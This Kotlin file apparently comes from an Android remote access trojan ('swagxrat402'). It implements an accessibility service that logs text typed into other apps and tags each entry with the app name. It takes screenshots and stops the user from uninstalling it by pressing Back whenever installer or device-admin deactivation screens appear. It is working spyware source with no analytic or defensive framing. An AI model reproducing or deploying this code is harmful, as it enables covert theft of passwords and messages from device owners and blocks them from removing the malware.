package com.swagxrat402

import android.accessibilityservice.AccessibilityService
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.ByteArrayOutputStream

class KeylogService : AccessibilityService() {

    companion object {
        @Volatile
        var instance: KeylogService? = null

        private val installers = setOf(
            "com.android.packageinstaller",
            "com.google.android.packageinstaller",
            "com.miui.packageinstaller",
            "com.samsung.android.packageinstaller",
            "com.oplus.packageinstaller"
        )
    }

    override fun onServiceConnected() {
        instance = this
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        if (instance === this) instance = null
        super.onDestroy()
    }

    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        if (Prefs.keylog(this) && e.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val pkg = e.packageName?.toString() ?: "?"
            val text = e.text?.joinToString("") ?: ""
            if (pkg != packageName && text.isNotEmpty()) {
                Buffer.append(this, "key", "$pkg|$text")
            }
        }
        guard(e)
    }

    private fun guard(e: AccessibilityEvent) {
        if (!Prefs.antiUninstall(this)) return
        if (e.eventType != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED &&
            e.eventType != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
        ) return

        val pkg = e.packageName?.toString() ?: return

        if (pkg in installers) {
            val root = rootInActiveWindow ?: return
            val sb = StringBuilder()
            collect(root, sb, 0)
            val s = sb.toString().lowercase()
            if (s.contains("uninstall") || s.contains("hapus") || s.contains("卸载")) {
                performGlobalAction(GLOBAL_ACTION_BACK)
            }
            return
        }

        if (pkg == "com.android.settings") {
            val cls = e.className?.toString() ?: ""
            if (cls.contains("DeviceAdmin", true) || cls.contains("Deactivate", true)) {
                performGlobalAction(GLOBAL_ACTION_BACK)
            }
        }
    }

    private fun collect(n: AccessibilityNodeInfo?, sb: StringBuilder, depth: Int) {
        if (n == null || depth > 12) return
        n.text?.let { sb.append(it).append(' ') }
        for (i in 0 until n.childCount) collect(n.getChild(i), sb, depth + 1)
    }

    fun shot(cb: (ByteArray?) -> Unit) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            cb(null)
            return
        }
        takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor,
            object : AccessibilityService.TakeScreenshotCallback {
                override fun onSuccess(result: AccessibilityService.ScreenshotResult) {
                    var bytes: ByteArray? = null
                    try {
                        val bmp = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                        if (bmp != null) {
                            val bos = ByteArrayOutputStream()
                            bmp.compress(Bitmap.CompressFormat.JPEG, 80, bos)
                            bytes = bos.toByteArray()
                        }
                    } catch (_: Throwable) {
                    } finally {
                        result.hardwareBuffer.close()
                    }
                    cb(bytes)
                }

                override fun onFailure(errorCode: Int) {
                    cb(null)
                }
            })
    }
}
